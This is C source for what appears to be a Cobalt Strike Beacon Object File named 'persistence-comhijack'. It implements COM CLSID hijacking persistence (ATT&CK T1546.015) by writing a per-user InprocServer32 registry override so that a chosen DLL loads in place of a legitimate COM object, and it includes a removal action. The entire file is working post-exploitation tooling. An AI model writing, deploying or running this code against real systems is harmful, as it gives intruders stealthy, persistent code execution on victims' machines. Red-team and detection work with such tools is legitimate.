#include <windows.h>
#include "beacon.h"

/* DFR imports — ADVAPI32 registry functions */
DECLSPEC_IMPORT LONG WINAPI ADVAPI32$RegCreateKeyExW(HKEY, LPCWSTR, DWORD, LPWSTR, DWORD, REGSAM, LPSECURITY_ATTRIBUTES, PHKEY, LPDWORD);
DECLSPEC_IMPORT LONG WINAPI ADVAPI32$RegSetValueExW(HKEY, LPCWSTR, DWORD, DWORD, const BYTE*, DWORD);
DECLSPEC_IMPORT LONG WINAPI ADVAPI32$RegDeleteValueW(HKEY, LPCWSTR);
DECLSPEC_IMPORT LONG WINAPI ADVAPI32$RegDeleteKeyW(HKEY, LPCWSTR);
DECLSPEC_IMPORT LONG WINAPI ADVAPI32$RegCloseKey(HKEY);

/* KERNEL32 for string helpers */
DECLSPEC_IMPORT int WINAPI KERNEL32$lstrlenW(LPCWSTR);
DECLSPEC_IMPORT LPWSTR WINAPI KERNEL32$lstrcpyW(LPWSTR, LPCWSTR);
DECLSPEC_IMPORT LPWSTR WINAPI KERNEL32$lstrcatW(LPWSTR, LPCWSTR);

/*
 * persistence-comhijack
 *
 * COM CLSID hijacking persistence (MITRE ATT&CK T1546.015).
 * Creates or removes a per-user COM object override under HKCU so that
 * when a target CLSID is loaded, our DLL is loaded instead of (or
 * before) the legitimate one.
 *
 * Arguments:
 *   action  (int)         — 0 = create, 1 = remove
 *   clsid   (wide string) — e.g. {BDB57FF2-79B9-4205-9447-F5FE85F37312}
 *   dllpath (wide string) — full path to DLL (create only)
 */
void go(char *args, int len) {
    datap parser;
    int action;
    wchar_t *clsid = NULL;
    wchar_t *dllpath = NULL;
    int clsidLen = 0;
    int dllpathLen = 0;

    BeaconDataParse(&parser, args, len);
    action   = BeaconDataInt(&parser);
    clsid    = (wchar_t *)BeaconDataExtract(&parser, &clsidLen);
    dllpath  = (wchar_t *)BeaconDataExtract(&parser, &dllpathLen);

    if (!clsid || clsidLen <= 2) {
        BeaconPrintf(CALLBACK_ERROR, "[-] CLSID argument is required");
        return;
    }

    /*
     * Build the registry key path:
     *   Software\Classes\CLSID\<clsid>\InprocServer32
     */
    wchar_t keyPath[512];
    wchar_t clsidKeyPath[512];

    /* Software\Classes\CLSID\<clsid> */
    KERNEL32$lstrcpyW(clsidKeyPath, L"Software\\Classes\\CLSID\\");
    KERNEL32$lstrcatW(clsidKeyPath, clsid);

    /* Software\Classes\CLSID\<clsid>\InprocServer32 */
    KERNEL32$lstrcpyW(keyPath, clsidKeyPath);
    KERNEL32$lstrcatW(keyPath, L"\\InprocServer32");

    if (action == 0) {
        /* ---- CREATE ---- */
        if (!dllpath || dllpathLen <= 2) {
            BeaconPrintf(CALLBACK_ERROR, "[-] DLL path is required for create action");
            return;
        }

        HKEY hKey = NULL;
        DWORD disposition = 0;
        LONG status;

        status = ADVAPI32$RegCreateKeyExW(
            HKEY_CURRENT_USER,
            keyPath,
            0, NULL,
            REG_OPTION_NON_VOLATILE,
            KEY_SET_VALUE,
            NULL,
            &hKey,
            &disposition
        );

        if (status != ERROR_SUCCESS) {
            BeaconPrintf(CALLBACK_ERROR, "[-] RegCreateKeyExW failed: %ld", status);
            return;
        }

        /* Set default value (NULL name) to DLL path */
        DWORD dllpathBytes = (DWORD)((KERNEL32$lstrlenW(dllpath) + 1) * sizeof(wchar_t));
        status = ADVAPI32$RegSetValueExW(
            hKey,
            NULL,       /* default value */
            0,
            REG_SZ,
            (const BYTE *)dllpath,
            dllpathBytes
        );

        if (status != ERROR_SUCCESS) {
            BeaconPrintf(CALLBACK_ERROR, "[-] Failed to set default value: %ld", status);
            ADVAPI32$RegCloseKey(hKey);
            return;
        }

        /* Set ThreadingModel = "Both" */
        wchar_t threadModel[] = L"Both";
        status = ADVAPI32$RegSetValueExW(
            hKey,
            L"ThreadingModel",
            0,
            REG_SZ,
            (const BYTE *)threadModel,
            (DWORD)(sizeof(threadModel))
        );

        if (status != ERROR_SUCCESS) {
            BeaconPrintf(CALLBACK_ERROR, "[-] Failed to set ThreadingModel: %ld", status);
            ADVAPI32$RegCloseKey(hKey);
            return;
        }

        ADVAPI32$RegCloseKey(hKey);

        BeaconPrintf(CALLBACK_OUTPUT, "[+] COM hijack created successfully");
        BeaconPrintf(CALLBACK_OUTPUT, "    CLSID: %S", clsid);
        BeaconPrintf(CALLBACK_OUTPUT, "    DLL:   %S", dllpath);
        BeaconPrintf(CALLBACK_OUTPUT, "    Key:   HKCU\\%S", keyPath);

    } else if (action == 1) {
        /* ---- REMOVE ---- */
        LONG status;

        /* Delete ThreadingModel value */
        HKEY hKey = NULL;
        status = ADVAPI32$RegCreateKeyExW(
            HKEY_CURRENT_USER,
            keyPath,
            0, NULL,
            REG_OPTION_NON_VOLATILE,
            KEY_SET_VALUE,
            NULL,
            &hKey,
            NULL
        );

        if (status == ERROR_SUCCESS) {
            ADVAPI32$RegDeleteValueW(hKey, L"ThreadingModel");
            ADVAPI32$RegDeleteValueW(hKey, NULL);  /* default value */
            ADVAPI32$RegCloseKey(hKey);
        }

        /* Delete InprocServer32 subkey */
        status = ADVAPI32$RegDeleteKeyW(HKEY_CURRENT_USER, keyPath);
        if (status != ERROR_SUCCESS) {
            BeaconPrintf(CALLBACK_ERROR, "[-] Failed to delete InprocServer32 key: %ld", status);
            return;
        }

        /* Delete CLSID parent key */
        status = ADVAPI32$RegDeleteKeyW(HKEY_CURRENT_USER, clsidKeyPath);
        if (status != ERROR_SUCCESS) {
            BeaconPrintf(CALLBACK_ERROR, "[-] Failed to delete CLSID key: %ld (may have other subkeys)", status);
            return;
        }

        BeaconPrintf(CALLBACK_OUTPUT, "[+] COM hijack removed successfully");
        BeaconPrintf(CALLBACK_OUTPUT, "    CLSID: %S", clsid);
        BeaconPrintf(CALLBACK_OUTPUT, "    Deleted: HKCU\\%S", clsidKeyPath);

    } else {
        BeaconPrintf(CALLBACK_ERROR, "[-] Invalid action: %d (use 0=create, 1=remove)", action);
    }
}
